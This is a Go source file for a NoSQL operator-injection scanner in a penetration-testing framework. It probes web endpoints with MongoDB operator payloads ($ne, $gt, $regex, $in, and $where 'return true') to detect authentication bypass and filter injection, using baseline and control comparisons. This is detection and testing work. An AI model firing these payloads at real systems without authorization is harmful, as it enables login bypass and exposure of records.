package nosqlinject

import (
	"context"
	"fmt"
	"net/http"
	"strconv"
	"strings"
	"time"

	"github.com/dukotah/tyto/internal/action"
	"github.com/dukotah/tyto/internal/state"
)

// Tool is the DETECTION half: it decides whether an endpoint lets a caller
// write query operators, and proves it with a differential. It reads data only
// incidentally (whatever the endpoint returns for a predicate the attacker
// controls) and never iterates to extract a value — that is nosqlextract, which
// is CategoryExploit, RiskHigh and approval-gated.
//
// CategoryScan / RiskMedium: the probes are a handful of GETs and POSTs with
// odd-shaped values. They are not read-only in the strictest sense — a POST to
// a login endpoint is a login attempt, and an injectable endpoint may return
// records it should not have — but they change no state the client can see and
// write nothing. The authentication-bypass probe does mint a session on a
// vulnerable target; that session is never used for anything and never stored.
type Tool struct {
	http *http.Client
	// budget is the hard request ceiling for one Execute. Overridable by the
	// operator through params, capped at detectBudgetMax.
	budget int
}

// New returns a detection Tool.
func New() *Tool {
	return &Tool{http: &http.Client{
		Timeout: 8 * time.Second,
		// A login that answers success with a 302 is common, and the 302 IS the
		// observation. Following it would compare the dashboard against the login
		// page and attribute the difference to the wrong thing.
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}, budget: detectBudget}
}

func (t *Tool) Name() string              { return "nosqlinject" }
func (t *Tool) Category() action.Category { return action.CategoryScan }
func (t *Tool) MaxRisk() action.RiskLevel { return action.RiskMedium }

const (
	// detectBudget bounds one detection run. Worst case per site is
	// 2 baselines + 1 control + len(operators) probes per field, plus the
	// all-fields pass and the three isolated filter-operator requests:
	// 6 fields x 7 + 7 + 3 = 52. Six sites fit inside 400 with room for the
	// discovery fetch.
	detectBudget    = 400
	detectBudgetMax = 1200

	bypassCVSS = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
	opCVSS     = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N"
)

// operators are the comparison operators a document store exposes inside a
// field's predicate. Each is spelled twice because a JSON body and a bracketed
// query string are different encodings of the same nested object.
//
// They are the generic MongoDB query operators from the public query language,
// not payloads chosen for any particular target: $ne and $gt make a predicate
// that matches a record the caller cannot name, and $regex makes one that
// matches everything. Any of the three turning a non-match into a match is the
// class.
var operators = []struct {
	label string
	// jsonValue is the raw JSON to put in the field's slot.
	jsonValue func(tok string) string
	// suffix is the bracketed key for query/form mode; "" means this operator
	// has no single-key spelling and is JSON-only.
	suffix string
	value  func(tok string) string
}{
	{"$ne", func(tok string) string { return `{"$ne":` + strconv.Quote(tok) + `}` },
		"[$ne]", func(tok string) string { return tok }},
	{"$gt", func(string) string { return `{"$gt":""}` },
		"[$gt]", func(string) string { return "" }},
	{"$regex", func(string) string { return `{"$regex":".*"}` },
		"[$regex]", func(string) string { return ".*" }},
	{"$in", func(tok string) string { return `{"$in":[` + strconv.Quote(tok) + `,null]}` },
		"", nil},
}

// filterOperators are operators that live at the FILTER level rather than
// inside one field's predicate. $where is the dangerous one: its argument is
// server-side JavaScript.
//
// They are probed in ISOLATION — the app's own conditions are dropped and only
// the operator is sent. A filter-level operator is ANDed with whatever else is
// in the filter, so sending it alongside a deliberately non-matching value
// would guarantee a non-match and hide the class. Dropping the fields is what
// makes the probe answer the question actually being asked: does an extra
// top-level key reach the filter at all.
var filterOperators = []struct {
	key   string
	value string
	label string
}{
	{"$where", "return true", "$where (server-side JavaScript)"},
	{"$expr", `{"$eq":[1,1]}`, "$expr"},
}

func (t *Tool) Execute(ctx context.Context, a action.Action) (action.Result, error) {
	res := action.Result{ActionID: a.ID, Tool: t.Name(), StartedAt: time.Now().UTC()}

	budget := t.budget
	if v, err := strconv.Atoi(strings.TrimSpace(a.Params["max_requests"])); err == nil && v > 0 {
		budget = min(v, detectBudgetMax)
	}
	cl := &client{http: t.http, budget: budget}

	sites, note := discover(ctx, cl, normalizeURL(a.Target), a.Params)
	if len(sites) == 0 {
		// NOT A FINDING. "This invocation had nothing to inject into" is a
		// statement about the invocation, not about the target.
		return res.NothingToTest("%s", note), nil
	}

	var notes []string
	for i := range sites {
		fs, ns := t.probeSite(ctx, cl, &sites[i], a.ID)
		res.Findings = append(res.Findings, fs...)
		notes = append(notes, ns...)
	}

	res.Success = true
	res.Output = fmt.Sprintf("%s: %s; %d site(s) probed in %d request(s), %d operator-injection issue(s)",
		a.Target, note, len(sites), cl.spent, len(res.Findings))
	if len(notes) > 0 {
		res.Output += "\n" + strings.Join(notes, "\n")
	}
	res.FinishedAt = time.Now().UTC()
	return res, nil
}

// probeSite runs the three phases against one site.
func (t *Tool) probeSite(ctx context.Context, cl *client, s *site, aID string) ([]state.Finding, []string) {
	var fs []state.Finding
	var notes []string

	// Phase 0: is this endpoint usable at all, and in the encoding we picked?
	base, err := cl.do(ctx, *s, probeSpec{})
	if err != nil {
		return nil, []string{"  " + s.endpoint + " [" + s.mode + "]: " + err.Error()}
	}
	// A JSON body the endpoint will not accept proves nothing about the endpoint.
	// Fall back to form encoding, which is the other way a framework gets handed
	// a nested object (name[$ne]=x in the body).
	if s.mode == modeJSON && (base.code == http.StatusUnsupportedMediaType ||
		base.code == http.StatusMethodNotAllowed || base.code == http.StatusNotImplemented) {
		notes = append(notes, fmt.Sprintf("  %s: HTTP %d for a JSON body; retried as form encoding",
			s.endpoint, base.code))
		s.mode = modeForm
	}

	// Phase 1: one field at a time. This is the shape that finds an injectable
	// search or lookup parameter, where a single predicate is the whole filter.
	bypassFound := false
	for _, f := range s.fields {
		if cl.exhausted() {
			notes = append(notes, "  request budget exhausted before "+s.endpoint+" field "+f)
			return fs, notes
		}
		d, why := fieldControl(ctx, cl, *s, f, false)
		if why != "" {
			notes = append(notes, "  "+s.endpoint+" ["+f+"]: "+why)
			continue
		}
		if fnd, ok := t.injectOperators(ctx, cl, *s, f, false, d, aID, len(fs)+1); ok {
			fs = append(fs, fnd)
			if fnd.Severity == state.SeverityCritical {
				bypassFound = true
			}
		}
	}

	// Phase 2: EVERY field at once. An authentication check ANDs its conditions,
	// so injecting one of two credentials leaves the other unsatisfiable and the
	// bypass is invisible. This is the pass that finds the login class, and it is
	// skipped for a single-field site because phase 1 already covered it.
	if len(s.fields) > 1 && !bypassFound && !cl.exhausted() {
		d, why := fieldControl(ctx, cl, *s, "", true)
		if why != "" {
			notes = append(notes, "  "+s.endpoint+" [all fields]: "+why)
		} else if fnd, ok := t.injectOperators(ctx, cl, *s, "", true, d, aID, len(fs)+1); ok {
			fs = append(fs, fnd)
		}
	}

	// Phase 3: filter-level operators, probed in isolation.
	if !cl.exhausted() {
		f, ns := t.injectFilterOperators(ctx, cl, *s, aID, len(fs)+1)
		fs = append(fs, f...)
		notes = append(notes, ns...)
	}
	return fs, notes
}

// control is the three observations a per-field claim rests on.
type control struct {
	base reply // field = a random non-matching string
	ctrl reply // field = the operator, as a STRING (or a benign bracketed key)
	sent []string
}

// fieldControl establishes the baseline and the control for one field (or for
// every field at once). A non-empty why means the field must be abandoned, and
// says which guard rejected it — the guards are the whole precision story, so
// they are reported rather than swallowed.
func fieldControl(ctx context.Context, cl *client, s site, field string, all bool) (control, string) {
	tok := token()
	sent := s.sentValues(tok)

	base, err := cl.do(ctx, s, probeSpec{field: field, all: all})
	if err != nil {
		return control{}, err.Error()
	}
	// The determinism check. A second baseline with different random values must
	// read identically; otherwise the endpoint's response varies on its own and
	// no later difference can be attributed to a payload.
	s2 := s
	s2.baseline = map[string]string{}
	for _, f := range s.fields {
		s2.baseline[f] = token()
	}
	base2, err := cl.do(ctx, s2, probeSpec{field: field, all: all})
	if err != nil {
		return control{}, err.Error()
	}
	sent = append(sent, s2.sentValues()...)
	if base.sig(sent) != base2.sig(sent) {
		return control{}, "response is not deterministic for two different non-matching values " +
			"(nonce, timestamp or echo of something unscrubbed), so a differential cannot be " +
			"attributed to a payload; field skipped"
	}

	// The control. Same content, non-operator SHAPE.
	var spec probeSpec
	switch s.mode {
	case modeJSON:
		spec = probeSpec{field: field, all: all, raw: strconv.Quote(operators[0].jsonValue(tok))}
	default:
		spec = probeSpec{field: field, all: all, suffix: "[tytoctl" + tok + "]", value: tok}
	}
	ctrl, err := cl.do(ctx, s, spec)
	if err != nil {
		return control{}, err.Error()
	}
	if ctrl.sig(sent) != base.sig(sent) {
		return control{}, "the control (the same payload in a NON-operator shape: " +
			controlDescription(s.mode) + ") already changes the response, so a change under the " +
			"operator shape cannot be attributed to operator semantics; field skipped"
	}
	return control{base: base, ctrl: ctrl, sent: sent}, ""
}

func controlDescription(mode string) string {
	if mode == modeJSON {
		return "the operator object sent as a JSON string"
	}
	return "a bracketed key that is not an operator"
}

// injectOperators tries each operator against a field (or all fields) and
// returns at most one finding — the first operator that produces the
// differential. One injectable field is one finding however many operators
// reach it.
func (t *Tool) injectOperators(ctx context.Context, cl *client, s site, field string, all bool,
	d control, aID string, n int) (state.Finding, bool) {

	for _, op := range operators {
		if cl.exhausted() {
			return state.Finding{}, false
		}
		tok := token()
		var spec probeSpec
		if s.mode == modeJSON {
			spec = probeSpec{field: field, all: all, raw: op.jsonValue(tok)}
		} else {
			if op.suffix == "" {
				continue // JSON-only operator
			}
			spec = probeSpec{field: field, all: all, suffix: op.suffix, value: op.value(tok)}
		}
		probe, err := cl.do(ctx, s, spec)
		if err != nil {
			return state.Finding{}, false
		}
		sent := append(append([]string{}, d.sent...), tok)
		if probe.sig(sent) == d.base.sig(sent) {
			continue // the operator shape changed nothing
		}

		where := "parameter " + field
		param := field
		if all {
			where = "every parameter (" + strings.Join(s.fields, ", ") + ")"
			param = strings.Join(s.fields, ",")
		}
		// The bypass claim is reserved for a probe that visibly succeeded where
		// the baseline was refused: a >=400 became a <400, or a session was
		// minted. Anything else is operator injection without a demonstrated
		// authorization consequence, and is reported as exactly that.
		bypass := (d.base.code >= 400 && probe.code < 400) || (!d.base.setCookie && probe.setCookie)

		title := fmt.Sprintf("NoSQL operator injection (%s) in %s", op.label, where)
		sev, cvss := state.SeverityHigh, opCVSS
		impact := "a caller controls part of the query predicate, so they can select records " +
			"the application never meant to expose to them"
		if bypass {
			title = fmt.Sprintf("Authentication/authorization bypass via NoSQL operator injection (%s) in %s",
				op.label, where)
			sev, cvss = state.SeverityCritical, bypassCVSS
			impact = "an unauthenticated caller reaches an authenticated response without " +
				"knowing any credential, because the credential comparison was replaced by a " +
				"predicate the caller wrote"
		}

		return state.Finding{
			ID:       fmt.Sprintf("NOSQLI-%s-%d", aID, n),
			Title:    title,
			Severity: sev,
			Target:   s.endpoint,
			Param:    param,
			Description: fmt.Sprintf(
				"%s accepts a nested query operator where it expected a scalar. The operator %s, "+
					"sent as %s, produced a different response from an unguessable non-matching "+
					"value — while the SAME payload in a non-operator shape (%s) produced a "+
					"response identical to the baseline, and two different non-matching values "+
					"produced identical responses. Content and determinism are therefore excluded; "+
					"the only difference that mattered was the SHAPE, which means the shape reached "+
					"the query.",
				s.endpoint, op.label, encodingName(s.mode), controlDescription(s.mode)),
			Evidence: fmt.Sprintf(
				"baseline (non-matching value)\n  %s\n  %s\n\ncontrol (%s, same content, no operator)\n  %s\n  %s\n\nprobe (%s as a query operator)\n  %s\n  %s",
				d.base.desc, d.base.excerpt(), controlDescription(s.mode), d.ctrl.desc, d.ctrl.excerpt(),
				op.label, probe.desc, probe.excerpt()),
			Repro:     probe.desc,
			Impact:    impact,
			Tool:      t.Name(),
			Validated: true,
			CVSS:      cvss,
			FoundAt:   time.Now().UTC(),
		}, true
	}
	return state.Finding{}, false
}

// injectFilterOperators probes the filter-level operators in isolation. The
// control is the same value under a key that is NOT an operator, so a finding
// requires that the DOLLAR-PREFIXED key specifically reached the filter.
func (t *Tool) injectFilterOperators(ctx context.Context, cl *client, s site, aID string, n int) ([]state.Finding, []string) {
	var fs []state.Finding
	var notes []string

	tok := token()
	ctlKey := "tytoctl" + tok
	base, err := cl.do(ctx, s, probeSpec{isolate: true, extra: map[string]string{ctlKey: "return true"}})
	if err != nil {
		return nil, []string{"  " + s.endpoint + " [filter operators]: " + err.Error()}
	}
	tok2 := token()
	base2, err := cl.do(ctx, s, probeSpec{isolate: true, extra: map[string]string{"tytoctl" + tok2: "return true"}})
	if err != nil {
		return nil, []string{"  " + s.endpoint + " [filter operators]: " + err.Error()}
	}
	sent := []string{tok, tok2}
	if base.sig(sent) != base2.sig(sent) {
		return nil, []string{"  " + s.endpoint + " [filter operators]: response not deterministic " +
			"for two different benign extra keys; skipped"}
	}

	for _, fo := range filterOperators {
		if cl.exhausted() {
			break
		}
		probe, err := cl.do(ctx, s, probeSpec{isolate: true, extra: map[string]string{fo.key: fo.value}})
		if err != nil {
			break
		}
		if probe.sig(sent) == base.sig(sent) {
			continue
		}
		sev, cvss := state.SeverityHigh, opCVSS
		impact := "a caller injects a condition into the query filter itself, outside any field " +
			"the application exposes"
		if fo.key == "$where" {
			sev, cvss = state.SeverityCritical, bypassCVSS
			impact = "the argument of $where is evaluated as server-side JavaScript by the " +
				"database, so a caller who reaches it controls a predicate the database runs — " +
				"which is both an authorization bypass and a denial-of-service primitive"
		}
		fs = append(fs, state.Finding{
			ID:       fmt.Sprintf("NOSQLI-%s-%d", aID, n+len(fs)),
			Title:    "Filter-level NoSQL operator injection (" + fo.label + ") at " + s.endpoint,
			Severity: sev,
			Target:   s.endpoint,
			Param:    fo.key,
			Description: fmt.Sprintf(
				"%s merges caller-supplied keys straight into the query filter. The key %q changed "+
					"the response, while the SAME value under a non-operator key (%s) returned the "+
					"baseline response, and two different non-operator keys returned identical "+
					"responses. The dollar-prefixed key is therefore reaching the filter, not being "+
					"treated as data. The application's own parameters were omitted from this probe "+
					"on purpose: a filter-level operator is ANDed with the rest of the filter, so a "+
					"deliberately non-matching value beside it would mask the class.",
				s.endpoint, fo.key, ctlKey),
			Evidence: fmt.Sprintf(
				"baseline (benign extra key)\n  %s\n  %s\n\nprobe (%s)\n  %s\n  %s",
				base.desc, base.excerpt(), fo.key, probe.desc, probe.excerpt()),
			Repro:     probe.desc,
			Impact:    impact,
			Tool:      t.Name(),
			Validated: true,
			CVSS:      cvss,
			FoundAt:   time.Now().UTC(),
		})
	}
	return fs, notes
}

func encodingName(mode string) string {
	switch mode {
	case modeJSON:
		return "a nested object in the JSON request body"
	case modeForm:
		return "a bracketed key in the form-encoded request body"
	default:
		return "a bracketed key in the query string"
	}
}
